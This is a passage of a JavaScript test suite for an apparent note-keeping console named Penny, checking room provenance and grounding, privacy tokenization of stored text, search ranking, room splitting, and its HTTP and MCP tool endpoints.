      const syncRes = await httpRequestJson(`${baseUrl}/api/storage/sync`, 'POST', { action: 'verify_roundtrip' });
      assert.strictEqual(syncRes.status, 200);
      assert.strictEqual(syncRes.json.ok, true);
      assert.strictEqual(syncRes.json.breach_check_clean, true);

      const html = fs.readFileSync(path.join(PROJECT_DIR, 'console.html'), 'utf8');
      for (const id of ['drawer_llm_provider', 'drawer_storage_backend', 'drawer_llm_tokenize', 'drawer_storage_tokenize']) {
        assert.ok(html.includes(`id="${id}"`), `Missing console UI control #${id}`);
      }
      return 'HTTP config/sync endpoints + console UI controls ok';
    } finally {
      try { srvProc.kill(); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  return s.finish();
}

async function runV37WritePathAndChatLedgerSuite(errorCodesSet, warnings) {
  const s = makeSuiteRunner(errorCodesSet, warnings);
  const StorageAdapter = require(path.join(PROJECT_DIR, 'storage_adapter.js'));

  await s.runCheck('Auto-capture origin_pointer, verbatim user/AI text & diagnostics Origin label', () => {
    const state = Engine.createInitialConsoleState();
    const u = Engine.appendMessage(state, { role: 'user', text: 'Never email clients on Sundays unless urgent.', room_id: 'room-general' });
    const created = Engine.create_fractal_room(state, {
      id: 'room-v37-sunday',
      title: 'Sunday Email Rule',
      subject: 'Never email clients on Sundays unless urgent.',
      reason: 'Preserve explicit weekend contact rule.',
      parent_room_id: 'room-general',
      origin_tool_name: 'penny_create_room',
      origin_user_verbatim: 'Never email clients on Sundays unless urgent.',
      origin_ai_response: 'Created Sunday Email Rule scoped to client communications.'
    });
    assert.strictEqual(created.ok, true);
    const rm = state.rooms['room-v37-sunday'];
    assert.ok(rm.origin_pointer && rm.origin_pointer.source_room_id === 'room-general');
    assert.ok(Number(rm.origin_pointer.chat_seq) > Number(u.seq));
    assert.strictEqual(rm.origin_pointer.tool_name, 'penny_create_room');
    assert.strictEqual(rm.origin_user_verbatim, 'Never email clients on Sundays unless urgent.');
    assert.strictEqual(rm.origin_ai_response, 'Created Sunday Email Rule scoped to client communications.');
    assert.ok(rm.yaml_spec.includes('origin_pointer:'));
    assert.ok(rm.yaml_spec.includes('grounding_status:'));
    const diag = Engine.computeRoomDiagnostics(state, 'room-v37-sunday');
    assert.ok(diag.origin_pointer_label.includes('room-general @ #'));
    assert.ok(diag.origin_pointer_label.includes('penny_create_room'));
    return `origin_pointer=${diag.origin_pointer_label}`;
  });

  await s.runCheck('Probation salience cap (0.45) clamps ungrounded AI drafts until grounded/verified', () => {
    const state = Engine.createInitialConsoleState();
    const created = Engine.create_fractal_room(state, {
      id: 'room-v37-probation',
      title: 'Billing Summary Draft',
      subject: 'Quarterly invoices settle net 60.',
      reason: 'Drafted by AI without matching verbatim source.',
      origin_user_verbatim: 'Always ship refrigerated freight with temperature sensors.',
      salience_base: 0.95
    });
    assert.strictEqual(created.ok, true);
    const rm = state.rooms['room-v37-probation'];
    assert.strictEqual(rm.grounding_status, 'PROBATION');
    assert.strictEqual(rm.salience_base, Engine.PROBATION_SALIENCE_CAP);

    Engine.update_room_notes(state, 'room-v37-probation', { salience_base: 0.99 });
    assert.strictEqual(state.rooms['room-v37-probation'].salience_base, Engine.PROBATION_SALIENCE_CAP);

    const g = Engine.ground_room_provenance(state, 'room-v37-probation', { human_approved: true });
    assert.strictEqual(g.ok, true);
    assert.strictEqual(g.grounding_status, 'GROUNDED');
    assert.strictEqual(g.salience_base, Engine.GROUNDED_SALIENCE_DEFAULT);

    const vc = Engine.verify_and_collapse(state, 'room-v37-probation', {
      summary: 'Verified billing summary.',
      verified_rule: 'Net 60 confirmed.',
      allow_unverified_collapse: true
    });
    assert.strictEqual(vc.ok, true);
    assert.strictEqual(state.rooms['room-v37-probation'].grounding_status, 'VERIFIED_GROUNDED');
    assert.ok(state.rooms['room-v37-probation'].salience_base >= Engine.VERIFIED_SALIENCE_DEFAULT);
    return '0.45 cap -> 0.72 grounded -> 0.85 verified ok';
  });

  await s.runCheck('clear_context_window keeps full history & pull_room_chat_history filters by room/cleared/around_seq', () => {
    const state = Engine.createInitialConsoleState();
    const rA = Engine.create_fractal_room(state, { id: 'room-v37-a', title: 'Alpha', reason: 'A', human_approved: true });
    const rB = Engine.create_fractal_room(state, { id: 'room-v37-b', title: 'Beta', reason: 'B', human_approved: true });
    assert.ok(rA.ok && rB.ok);
    const m1 = Engine.appendMessage(state, { role: 'user', text: 'Alpha secret note one', room_id: 'room-v37-a' });
    Engine.appendMessage(state, { role: 'user', text: 'Beta unrelated note', room_id: 'room-v37-b' });
    Engine.clear_context_window(state);
    Engine.appendMessage(state, { role: 'user', text: 'Alpha fresh post-clear note', room_id: 'room-v37-a' });

    assert.strictEqual(state.chat_clear_history.length, 1);
    const onlyClearedA = Engine.pull_room_chat_history(state, { room_id: 'room-v37-a', only_cleared: true });
    assert.strictEqual(onlyClearedA.ok, true);
    assert.strictEqual(onlyClearedA.messages.length, 1);
    assert.strictEqual(onlyClearedA.messages[0].text, 'Alpha secret note one');
    assert.strictEqual(onlyClearedA.messages[0].is_cleared, true);

    const allA = Engine.pull_room_chat_history(state, { room_id: 'room-v37-a', include_cleared: true });
    assert.strictEqual(allA.messages.length, 2);
    assert.strictEqual(allA.cleared_count, 1);
    assert.strictEqual(allA.active_count, 1);

    const around = Engine.pull_room_chat_history(state, { room_id: 'room-v37-a', around_seq: m1.seq, window: 0 });
    assert.strictEqual(around.messages.length, 1);
    assert.strictEqual(around.messages[0].seq, m1.seq);
    return 'clear epochs + room/cleared/around_seq filters ok';
  });

  await s.runCheck('Graph-Bolt storage tokenizes origin_user_verbatim & origin_ai_response with zero leaks', () => {
    const salt = 'qa-v37-salt-secret-999';
    const state = Engine.createInitialConsoleState();
    Engine.create_fractal_room(state, {
      id: 'room-v37-priv',
      title: 'Private Deal',
      subject: 'Negotiate broker fee.',
      reason: 'Track private negotiation.',
      origin_user_verbatim: 'Email Sarah Vance at sarah.vance@example.com about $4,850 quote.',
      origin_ai_response: 'Logged quote for Sarah Vance ($4,850).'
    });
    const enc = StorageAdapter.tokenizeStateForStorage(state, { accountSalt: salt });
    assert.strictEqual(enc.ok, true, enc.error);
    const serialized = JSON.stringify(enc.stored_state);
    assert.ok(!serialized.includes('sarah.vance@example.com'), 'Email leaked in verbatim field');
    assert.ok(!serialized.includes('4,850'), 'Currency leaked in verbatim field');
    const dec = StorageAdapter.detokenizeStateFromStorage(enc.stored_state, { accountSalt: salt });
    assert.strictEqual(dec.ok, true, dec.error);
    assert.ok(dec.state.rooms['room-v37-priv'].origin_user_verbatim.includes('sarah.vance@example.com'));
    assert.ok(dec.state.rooms['room-v37-priv'].origin_ai_response.includes('4,850'));
    return 'verbatim receipts tokenized & restored losslessly';
  });

  await s.runCheck('Polarity/negation guard catches Always-vs-Never flip and allows matching negative draft', () => {
    const flip = Engine.evaluateWritePathGrounding({
      title: 'Sunday Email Rule',
      subject: 'Always email clients on Sundays.',
      origin_user_verbatim: 'Never email clients on Sundays.'
    });
    assert.strictEqual(flip.grounded, false);
    assert.strictEqual(flip.status, 'PROBATION');
    assert.strictEqual(flip.polarity_mismatch, true);

    const state = Engine.createInitialConsoleState();
    Engine.create_fractal_room(state, {
      id: 'room-v37-flip',
      title: 'Sunday Email Rule',
      subject: 'Always email clients on Sundays.',
      reason: 'Inverted AI summary.',
      origin_user_verbatim: 'Never email clients on Sundays.'
    });
    assert.strictEqual(state.rooms['room-v37-flip'].grounding_status, 'PROBATION');
    assert.strictEqual(state.rooms['room-v37-flip'].salience_base, Engine.PROBATION_SALIENCE_CAP);

    const good = Engine.evaluateWritePathGrounding({
      title: 'Sunday Email Rule',
      subject: 'Never email clients on Sundays.',
      origin_user_verbatim: 'Never email clients on Sundays.'
    });
    assert.strictEqual(good.grounded, true);
    assert.strictEqual(good.status, 'GROUNDED');
    assert.strictEqual(good.polarity_mismatch, false);
    return `flip=${flip.polarity_detail} (sal 0.45), matching negative=GROUNDED`;
  });

  await s.runCheck('HTTP /api/console/chat-history, /api/console/ground-room & MCP penny_pull_chat_history', async () => {
    const testPort = await getFreePort();
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-v37-'));
    const stateFile = path.join(tmpDir, 'exocortex_console.json');
    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, {
        PORT: String(testPort),
        PENNY_DATA_DIR: tmpDir,
        PENNY_STATE_FILE: stateFile,
        PENNY_AUTH_DISABLED: '1',
        PENNY_DISABLE_CLOUD_WORKER: '1',
        PENNY_DISABLE_TUNNEL: '1'
      }),
      windowsHide: true,
      stdio: ['ignore', 'pipe', 'pipe']
    });
    const baseUrl = `http://127.0.0.1:${testPort}`;
    try {
      await waitForServerReady(baseUrl);
      const chatRes = await httpRequestJson(`${baseUrl}/api/console/chat`, 'POST', {
        message: 'Track freight broker Alpha rate at $1,900',
        offline: true
      });
      assert.strictEqual(chatRes.status, 200);
      await httpRequestJson(`${baseUrl}/api/console/controller`, 'POST', { action: 'clear_context' });
      const histRes = await httpRequestJson(`${baseUrl}/api/console/chat-history?room_id=room-general&only_cleared=true`, 'GET');
      assert.strictEqual(histRes.status, 200);
      assert.strictEqual(histRes.json.ok, true);
      assert.ok(histRes.json.messages.length >= 1);

      const gRes = await httpRequestJson(`${baseUrl}/api/console/ground-room`, 'POST', {
        room_id: 'room-general',
        human_approved: true
      });
      assert.strictEqual(gRes.status, 200);
      assert.strictEqual(gRes.json.grounding_status, 'GROUNDED');

      const reqs = [
        JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2024-11-05' } }),
        JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'penny_pull_chat_history', arguments: { room_id: 'room-general', only_cleared: true } } })
      ].join('\n') + '\n';
      const mcpRes = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: reqs,
        encoding: 'utf8',
        timeout: 10000,
        windowsHide: true,
        env: Object.assign({}, process.env, {
          PENNY_DATA_DIR: tmpDir,
          PENNY_STATE_FILE: stateFile
        })
      });
      assert.strictEqual(mcpRes.status, 0, mcpRes.stderr);
      const lines = String(mcpRes.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const toolOut = JSON.parse(lines.find(m => m.id === 2).result.content[0].text);
      assert.strictEqual(toolOut.ok, true);
      assert.ok(toolOut.messages.length >= 1);
      return 'HTTP chat-history/ground-room + MCP penny_pull_chat_history ok';
    } finally {
      try { srvProc.kill(); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  return s.finish();
}

async function runNodeTopicSearchSuite(errorCodesSet, warnings) {
  const s = makeSuiteRunner(errorCodesSet, warnings);

  await s.runCheck('Weighted topic ranking, salience boost & INV_2 lightweight results', () => {
    const state = Engine.createInitialConsoleState();
    const longBody = 'freight dispatch lane '.repeat(40);
    Engine.create_fractal_room(state, {
      id: 'room-srch-probation',
      title: 'Freight Dispatch Rules',
      subject: 'Freight dispatch lane timing.',
      body: longBody,
      reason: 'Draft ungrounded note.'
    });
    Engine.create_fractal_room(state, {
      id: 'room-srch-grounded',
      title: 'Freight Dispatch Rules',
      subject: 'Freight dispatch lane timing.',
      body: longBody,
      reason: 'Approved freight dispatch contract.',
      human_approved: true
    });
    const res = Engine.search_rooms(state, { query: 'freight dispatch' });
    assert.strictEqual(res.ok, true);
    assert.strictEqual(res.total_matches, 2);
    assert.strictEqual(res.results[0].room_id, 'room-srch-grounded', 'Grounded room (sal 0.72) must outrank probation (sal 0.45)');
    assert.strictEqual(res.results[0].body, undefined, 'INV_2: full body must not be returned');
    assert.strictEqual(res.results[0].lean_code, undefined, 'INV_2: raw lean_code must not be returned');
    assert.ok(res.results[0].snippet.length <= 185);
    assert.ok(res.results[0].matched_fields.includes('title'));

    // Word-boundary exact token scoring: CAL-REEFER-88 must beat filler #884 containing "calibration"
    Engine.create_fractal_room(state, {
      id: 'room-scale-fill-884',
      title: 'logistics calibration record #884',
      subject: 'Routine logistics calibration checkpoint #884.',
      body: 'Routine calibration notes referencing record #884 and cal checks.',
      reason: 'Distractor room.',
      human_approved: true
    });
    Engine.create_fractal_room(state, {
      id: 'room-b3-freight-temp',
      title: 'Reefer Temp Calibration',
      subject: 'Keep cold chain trailers below 38 degrees.',
      body: 'Active code marker CAL-REEFER-88.',
      reason: 'Exact marker room.',
      human_approved: true
    });
    const wbRes = Engine.search_rooms(state, { query: 'CAL-REEFER-88', limit: 5 });
    assert.strictEqual(wbRes.results[0].room_id, 'room-b3-freight-temp', 'Word-boundary exact token CAL-REEFER-88 must outrank #884');
    // Also verify WeakMap cache invalidates when a new room is added
    Engine.create_fractal_room(state, {
      id: 'room-srch-cache-fresh',
      title: 'Quantum Potato Marker',
      reason: 'Added after prior search to test index invalidation.',
      human_approved: true
    });
    const freshRes = Engine.search_rooms(state, { query: 'Quantum Potato' });
    assert.strictEqual(freshRes.results[0].room_id, 'room-srch-cache-fresh');
    return `top=${res.results[0].room_id} score=${res.results[0].score} > ${res.results[1].score} + word-boundary + cache refresh ok`;
  });

  await s.runCheck('INV_3 stale suppression hides STALE rooms unless include_stale=true', () => {
    const state = Engine.createInitialConsoleState();
    Engine.create_fractal_room(state, { id: 'room-srch-old', title: 'Legacy Tariffs', reason: 'Old tariff sheet.', human_approved: true });
    Engine.create_fractal_room(state, { id: 'room-srch-new', title: 'Current Tariffs', reason: 'New tariff sheet.', human_approved: true });
    Engine.mark_room_stale(state, 'room-srch-old', { superseded_by_id: 'room-srch-new', reason: 'Updated.' });

    const defRes = Engine.search_rooms(state, { query: 'tariffs' });
    assert.strictEqual(defRes.results.length, 1);
    assert.strictEqual(defRes.results[0].room_id, 'room-srch-new');

    const withStale = Engine.search_rooms(state, { query: 'tariffs', include_stale: true });
    assert.strictEqual(withStale.results.length, 2);
    assert.strictEqual(withStale.results[0].room_id, 'room-srch-new', 'Active room must outrank STALE');
    assert.strictEqual(withStale.results[1].room_id, 'room-srch-old');
    return 'STALE hidden by default, ranked last when include_stale=true';
  });

  await s.runCheck('include_chat finds topics buried only in cleared chat turns', () => {
    const state = Engine.createInitialConsoleState();
    Engine.create_fractal_room(state, { id: 'room-srch-chat', title: 'Operations Notes', reason: 'Ops room.', human_approved: true });
    const msg = Engine.appendMessage(state, {
      role: 'user',
      text: 'Remember the special reefer thermometer calibration code ZEBRA-77.',
      room_id: 'room-srch-chat',
      preserve_room_body: true
    });
    Engine.clear_context_window(state);

    const noChat = Engine.search_rooms(state, { query: 'ZEBRA-77', include_chat: false });
    assert.strictEqual(noChat.total_matches, 0);

    const withChat = Engine.search_rooms(state, { query: 'ZEBRA-77', include_chat: true });
    assert.strictEqual(withChat.total_matches, 1);
    assert.strictEqual(withChat.results[0].room_id, 'room-srch-chat');
    assert.ok(withChat.results[0].matched_fields.includes('chat_history'));
    assert.ok(withChat.results[0].matched_chat_seqs.includes(msg.seq));
    assert.ok(withChat.results[0].snippet.includes('ZEBRA-77'));
    return `matched cleared chat #${msg.seq}`;
  });

  await s.runCheck('HTTP /api/console/search, MCP penny_search_rooms & console UI search inputs', async () => {
    const testPort = await getFreePort();
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-srch-'));
    const stateFile = path.join(tmpDir, 'exocortex_console.json');
    const initState = Engine.createInitialConsoleState();
    Engine.create_fractal_room(initState, {
      id: 'room-srch-http',
      title: 'Cold Chain Compliance',
      subject: 'Monitor trailer temperature alarms.',
      reason: 'Safety contract.',
      human_approved: true
    });
    fs.writeFileSync(stateFile, JSON.stringify(initState, null, 2), 'utf8');

    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, {
        PORT: String(testPort),
        PENNY_DATA_DIR: tmpDir,
        PENNY_STATE_FILE: stateFile,
        PENNY_AUTH_DISABLED: '1',
        PENNY_DISABLE_CLOUD_WORKER: '1',
        PENNY_DISABLE_TUNNEL: '1'
      }),
      windowsHide: true,
      stdio: ['ignore', 'pipe', 'pipe']
    });
    const baseUrl = `http://127.0.0.1:${testPort}`;
    try {
      await waitForServerReady(baseUrl);
      const httpRes = await httpRequestJson(`${baseUrl}/api/console/search?q=cold+chain`, 'GET');
      assert.strictEqual(httpRes.status, 200);
      assert.strictEqual(httpRes.json.ok, true);
      assert.strictEqual(httpRes.json.results[0].room_id, 'room-srch-http');

      const reqs = [
        JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2024-11-05' } }),
        JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'penny_search_rooms', arguments: { query: 'trailer temperature' } } })
      ].join('\n') + '\n';
      const mcpRes = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: reqs,
        encoding: 'utf8',
        timeout: 10000,
        windowsHide: true,
        env: Object.assign({}, process.env, { PENNY_DATA_DIR: tmpDir, PENNY_STATE_FILE: stateFile })
      });
      assert.strictEqual(mcpRes.status, 0, mcpRes.stderr);
      const lines = String(mcpRes.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const toolOut = JSON.parse(lines.find(m => m.id === 2).result.content[0].text);
      assert.strictEqual(toolOut.ok, true);
      assert.strictEqual(toolOut.results[0].room_id, 'room-srch-http');

      const html = fs.readFileSync(path.join(PROJECT_DIR, 'console.html'), 'utf8');
      assert.ok(html.includes('id="diag_search_input"'));
      assert.ok(html.includes('id="drawer_room_search"'));
      return 'HTTP + MCP penny_search_rooms + UI search inputs ok';
    } finally {
      try { srvProc.kill(); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  return s.finish();
}

async function runSemanticSimilarityAndMincutSplitSuite(errorCodesSet, warnings) {
  const s = makeSuiteRunner(errorCodesSet, warnings);

  await s.runCheck('compute_room_relatedness ranks shared symbols + THEN->IF causal pipe above unrelated room', () => {
    const state = Engine.createInitialConsoleState();
    Engine.create_fractal_room(state, {
      id: 'room-rel-a',
      title: 'Public Repo AI Training Gate',
      subject: 'Evaluate AI opt-out for public repository content.',
      reason: 'Primary AI policy contract.',
      logic_contract: { if_inputs: ['is_public_repo', 'ai_opt_out'], do_action: 'Check training permission', then_outputs: ['ai_training_allowed'] },
      human_approved: true
    });
    Engine.create_fractal_room(state, {
      id: 'room-rel-b',
      title: 'Copilot Model Training Logger',
      subject: 'Audit repository AI training consent logs.',
      reason: 'Consumes training permission output.',
      logic_contract: { if_inputs: ['ai_training_allowed', 'user_plan'], do_action: 'Log training consent event', then_outputs: ['audit_logged'] },
      human_approved: true
    });
    Engine.create_fractal_room(state, {
      id: 'room-rel-c',
      title: 'Bakery Sourdough Recipe',
      subject: 'Hydration ratio and oven steam timing.',
      reason: 'Completely unrelated note.',
      logic_contract: { if_inputs: ['flour_grams', 'water_temp'], do_action: 'Bake crusty loaf', then_outputs: ['loaf_ready'] },
      human_approved: true
    });
    const rel = Engine.compute_room_relatedness(state, 'room-rel-a');
    assert.strictEqual(rel.ok, true);
    assert.strictEqual(rel.ranked[0].room_id, 'room-rel-b');
    assert.ok(rel.ranked[0].shared_pipe_vars.includes('ai_training_allowed'), 'Expected causal pipe var ai_training_allowed');
    assert.ok(rel.ranked[0].relatedness_pct > rel.ranked[1].relatedness_pct, 'Causal sibling must score higher than bakery');
    assert.strictEqual(rel.ranked[1].room_id, 'room-rel-c');
    return `${rel.ranked[0].room_id}=${rel.ranked[0].relatedness_pct}% vs ${rel.ranked[1].room_id}=${rel.ranked[1].relatedness_pct}%`;
  });

  await s.runCheck('Smart min-cut split_room() cleaves on topic shift and wires sibling BRIDGES_TO edge', () => {
    const state = Engine.createInitialConsoleState();
    const mixedBody = [
      'Refrigerated freight trailer temperature sensor must stay below 38 degrees Fahrenheit.',
      'Check reefer compressor telemetry alarms before every refrigerated freight dispatch.',
      'Log trailer cooling temperature readings during refrigerated freight transit.',
      'Seal refrigerated trailer doors immediately after freight thermometer verification.',
      'Quarterly payroll tax filings require federal withholding reconciliation.',
      'Submit quarterly payroll tax vouchers before the statutory IRS deadline.',
      'Verify employee payroll tax withholding tables each fiscal quarter.'
    ].join('\n');
    Engine.create_fractal_room(state, {
      id: 'room-mincut-src',
      title: 'Mixed Freight & Payroll Notes',
      body: mixedBody,
      reason: 'Mixed notes to test semantic min-cut seam.',
      human_approved: true
    });
    const sp = Engine.split_room(state, 'room-mincut-src');
    assert.strictEqual(sp.ok, true);
    assert.strictEqual(sp.split_strategy, 'semantic_min_cut');
    assert.strictEqual(sp.sibling_bridges_created, 1);
    const c1 = state.rooms[sp.children[0].id];
    const c2 = state.rooms[sp.children[1].id];
    assert.ok(c1.body.includes('Refrigerated freight') && !c1.body.includes('payroll tax'), `Part 1 should stay freight-only: ${c1.body}`);
    assert.ok(c2.body.includes('payroll tax') && !c2.body.includes('Refrigerated freight'), `Part 2 should stay payroll-only: ${c2.body}`);
    assert.ok(c1.origin_pointer && c1.origin_pointer.source_room_id === 'room-mincut-src' && c1.origin_pointer.tool_name === 'split_room');
    const bridge = state.edges.find(e => e.type === 'BRIDGES_TO' && e.source_id === c1.id && e.target_id === c2.id);
    assert.ok(bridge && bridge.reason.includes('Sibling split bridge'), 'Missing sibling BRIDGES_TO edge');
    return `clean seam at ${sp.seam_relatedness_pct}% + sibling BRIDGES_TO ok`;
  });

  await s.runCheck('Multi-output STE clustering preserves shared INPUTs & recursive split shrinks >2600 tok room', () => {
    const state = Engine.createInitialConsoleState();
    const steSpec = [
      'INPUT is_active : Bool',
      'INPUT has_consent : Bool',
      'OUTPUT allow_email : Bool DEFAULT false',
      'OUTPUT allow_export : Bool DEFAULT false',
      'FORBID allow_email WHEN has_consent IS false',
      'WHEN is_active IS true AND has_consent IS true THEN allow_email MUST BE true',
      'FORBID allow_export WHEN is_active IS false',
      'WHEN is_active IS true AND has_consent IS true THEN allow_export MUST BE true'
    ].join('\n');
    Engine.create_fractal_room(state, {
      id: 'room-ste-multi',
      title: 'Multi-Output Policy',
      body: 'Email consent rule for active accounts.\nExport data rule for active accounts.',
      ste_spec: steSpec,
      reason: 'Two outputs inside one room.',
      human_approved: true
    });
    state.rooms['room-ste-multi'].ste_spec = steSpec;
    const steSplit = Engine.split_room(state, 'room-ste-multi');
    assert.strictEqual(steSplit.ok, true);
    assert.strictEqual(steSplit.split_strategy, 'ste_symbol_cluster');
    assert.strictEqual(steSplit.ste_split_check.ok, true, JSON.stringify(steSplit.ste_split_check));
    for (const ch of steSplit.children) {
      const rm = state.rooms[ch.id];
      assert.ok(rm.ste_spec.includes('INPUT is_active : Bool'), `Missing shared INPUT in ${ch.id}`);
      assert.ok(rm.ste_spec.includes('INPUT has_consent : Bool'), `Missing shared INPUT in ${ch.id}`);
    }

    const bigLines = [];
    for (let i = 0; i < 40; i++) {
      bigLines.push(`Line ${i}: ${'alpha logistics schedule dispatch container '.repeat(8)}`);
    }
    Engine.create_fractal_room(state, {
      id: 'room-rec-big',
      title: 'Huge Room',
      body: bigLines.join('\n'),
      reason: 'Stress recursive INV_4 split.',
      human_approved: true
    });
    assert.ok(state.rooms['room-rec-big'].token_est > Engine.ROOM_SPLIT_TOKEN_THRESHOLD);
    const recRes = Engine.split_room(state, 'room-rec-big', null, { recursive: true, max_depth: 4 });
    assert.strictEqual(recRes.ok, true);
    assert.ok(recRes.recursive_splits.length >= 1, 'Expected recursive child splits');
    const leaves = Object.values(state.rooms).filter(r => r.id.startsWith('room-rec-big-sub-') && !String(r.body || '').startsWith('[Collapsed after INV_4 split'));
    assert.ok(leaves.length >= 3, `Expected >=3 leaf rooms, got ${leaves.length}`);
    for (const lf of leaves) {
      assert.ok(Number(lf.token_est || 0) <= Engine.ROOM_SPLIT_TOKEN_THRESHOLD, `Leaf ${lf.id} exceeded 1200 tokens (${lf.token_est})`);
    }
    return `ste_symbol_cluster ok + recursive split -> ${leaves.length} leaves <= 1200 tok`;
  });

  await s.runCheck('HTTP /api/console/related & 49th MCP tool penny_get_related_rooms', async () => {
    const testPort = await getFreePort();
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-rel-'));
    const stateFile = path.join(tmpDir, 'exocortex_console.json');
    const initState = Engine.createInitialConsoleState();
    Engine.create_fractal_room(initState, {
      id: 'room-http-rel-1',
      title: 'Invoice Tax Check',
      logic_contract: { if_inputs: ['invoice_total'], do_action: 'Compute tax', then_outputs: ['tax_amount'] },
      reason: 'Tax rule.',
      human_approved: true
    });
    Engine.create_fractal_room(initState, {
      id: 'room-http-rel-2',
      title: 'Invoice Total Payout',
      logic_contract: { if_inputs: ['tax_amount', 'invoice_total'], do_action: 'Pay invoice', then_outputs: ['payout_sent'] },
      reason: 'Payout rule.',
      human_approved: true
    });
    fs.writeFileSync(stateFile, JSON.stringify(initState, null, 2), 'utf8');

    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, {
        PORT: String(testPort),
        PENNY_DATA_DIR: tmpDir,
        PENNY_STATE_FILE: stateFile,
        PENNY_AUTH_DISABLED: '1',
        PENNY_DISABLE_CLOUD_WORKER: '1',
        PENNY_DISABLE_TUNNEL: '1'
      }),
      windowsHide: true,
      stdio: ['ignore', 'pipe', 'pipe']
    });
    const baseUrl = `http://127.0.0.1:${testPort}`;
    try {
      await waitForServerReady(baseUrl);
      const httpRes = await httpRequestJson(`${baseUrl}/api/console/related?room_id=room-http-rel-1`, 'GET');
      assert.strictEqual(httpRes.status, 200);
      assert.strictEqual(httpRes.json.ok, true);
      assert.strictEqual(httpRes.json.ranked[0].room_id, 'room-http-rel-2');

      const reqs = [
        JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2024-11-05' } }),
        JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'penny_get_related_rooms', arguments: { room_id: 'room-http-rel-1' } } })
      ].join('\n') + '\n';
      const mcpRes = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: reqs,
        encoding: 'utf8',
        timeout: 10000,
        windowsHide: true,
        env: Object.assign({}, process.env, { PENNY_DATA_DIR: tmpDir, PENNY_STATE_FILE: stateFile })
      });
      assert.strictEqual(mcpRes.status, 0, mcpRes.stderr);
      const lines = String(mcpRes.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const toolOut = JSON.parse(lines.find(m => m.id === 2).result.content[0].text);
      assert.strictEqual(toolOut.ok, true);
      assert.strictEqual(toolOut.ranked[0].room_id, 'room-http-rel-2');
      return 'HTTP /api/console/related + MCP penny_get_related_rooms ok';
    } finally {
      try { srvProc.kill(); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  return s.finish();
}

async function runInvestigatorDomainLensSuite(errorCodesSet, warnings) {
  const s = makeSuiteRunner(errorCodesSet, warnings);

  await s.runCheck('evalInvestigatorLens & Engine.investigate_rooms (built-in, custom_rules, read-only, cross-project bridges)', () => {
    assert.strictEqual(Engine.evalInvestigatorLens({ anchorPresent: false, requirementPresent: false, lawContradicted: true }), 'contradictionAnomaly');
    assert.strictEqual(Engine.evalInvestigatorLens({ anchorPresent: true, requirementPresent: true, lawContradicted: true }), 'contradictionAnomaly');
    assert.strictEqual(Engine.evalInvestigatorLens({ anchorPresent: true, requirementPresent: false, lawContradicted: false }), 'missingElementGap');
    assert.strictEqual(Engine.evalInvestigatorLens({ anchorPresent: true, requirementPresent: true, lawContradicted: false }), 'verifiedSupports');
    assert.strictEqual(Engine.evalInvestigatorLens({ anchorPresent: false, requirementPresent: true, lawContradicted: false }), 'notApplicable');

    const state = Engine.createInitialConsoleState();
    Engine.create_project(state, { id: 'proj-inv-a', title: 'Investigator Alpha', core_goal: 'Test Investigator lens A.' });
    Engine.create_project(state, { id: 'proj-inv-b', title: 'Investigator Beta', core_goal: 'Test cross-project bridge B.' });
    Engine.create_fractal_room(state, {
      id: 'room-inv-ok',
      project_id: 'proj-inv-a',
      title: 'Token Server Auth Boundary',
      subject: 'HTTP MCP server authentication enforces fail-closed allowlist guard and zero-egress lock.',
      reason: 'Hardened server boundary room.',
      human_approved: true
    });
    Engine.create_fractal_room(state, {
      id: 'room-inv-gap',
      project_id: 'proj-inv-a',
      title: 'Remote Worker HTTP Client',
      subject: 'Remote worker sends HTTP token payloads to remote server endpoints.',
      reason: 'Missing hardening requirement keywords.',
      human_approved: true
    });
    Engine.create_fractal_room(state, {
      id: 'room-inv-contra',
      project_id: 'proj-inv-a',
      title: 'Contested MCP Token Bridge',
      subject: 'MCP server token bridge currently under contradiction review.',
      reason: 'Active CONTRADICTS edge room.',
      human_approved: true
    });
    Engine.create_fractal_room(state, {
      id: 'room-inv-bridge-target',
      project_id: 'proj-inv-b',
      title: 'Cross-Project HTTP Auth Guard',
      subject: 'HTTP MCP server authentication enforces fail-closed allowlist guard and zero-egress lock.',
      reason: 'Mirrors hardening pattern in second project.',
      human_approved: true
    });
    Engine.add_web_edge(state, {
      source_id: 'room-inv-contra',
      target_id: 'room-inv-ok',
      type: 'CONTRADICTS',
      reason: 'Synthetic active contradiction for lens check.'
    });

    const beforeKeys = Object.keys(state.rooms).sort().join('|');
    const rep = Engine.investigate_rooms(state, {
      lens: 'code-architecture',
      project_id: 'proj-inv-a',
      top: 10
    });
    const afterKeys = Object.keys(state.rooms).sort().join('|');
    assert.strictEqual(rep.ok, true);
    assert.strictEqual(beforeKeys, afterKeys, 'investigate_rooms must be strictly read-only with no __inv_probe_* residue');
